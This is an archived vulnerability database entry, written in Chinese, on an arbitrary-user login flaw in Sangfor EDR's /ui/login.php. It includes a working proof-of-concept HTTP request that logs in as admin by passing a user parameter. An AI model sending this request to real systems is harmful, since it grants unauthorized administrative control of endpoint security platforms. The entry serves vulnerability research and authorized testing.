---
title: 深信服 EDR /ui/login.php 任意用户登录漏洞
cve: ''
severity: 严重
type: 逻辑漏洞
vendor: 深信服
product: 深信服EDR
published: '2021-03-11'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/e4c3e5c1-bdf8-4eb9-ad87-2c91c5a683cd
biupoc_url: https://poc.biu.life/ti/lbk0zWFQtMONv5TLfwtDVbEf1N_3wX0ab0j57iE3ejdlechoZXrUmhva9BL-6dJQsdZKkvFTIpUFKBN8FH4eNGex63QgUFAYAoRdR8NoBg
references:
- https://stack.chaitin.com/vuldb/detail/e4c3e5c1-bdf8-4eb9-ad87-2c91c5a683cd
---

# 深信服 EDR /ui/login.php 任意用户登录漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/lbk0zWFQtMONv5TLfwtDVbEf1N_3wX0ab0j57iE3ejdlechoZXrUmhva9BL-6dJQsdZKkvFTIpUFKBN8FH4eNGex63QgUFAYAoRdR8NoBg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：逻辑漏洞
- **影响产品**：深信服EDR
- **收录日期**：2021-03-11
- **PoC 状态**：Public

## 描述

深信服 EDR，即终端检测响应平台，其低版本登录逻辑存在逻辑缺陷，导致可以任意用户登录后台管理界面。

## PoC

```http
GET /ui/login.php?user=admin HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.6 Safari/605.1.15
```

独立文件：[`pocs/2021/2021_深信服-edr-ui-login-php-任意用户登录漏洞.http`](../../pocs/2021/2021_深信服-edr-ui-login-php-任意用户登录漏洞.http)


## 参考链接

- https://stack.chaitin.com/vuldb/detail/e4c3e5c1-bdf8-4eb9-ad87-2c91c5a683cd
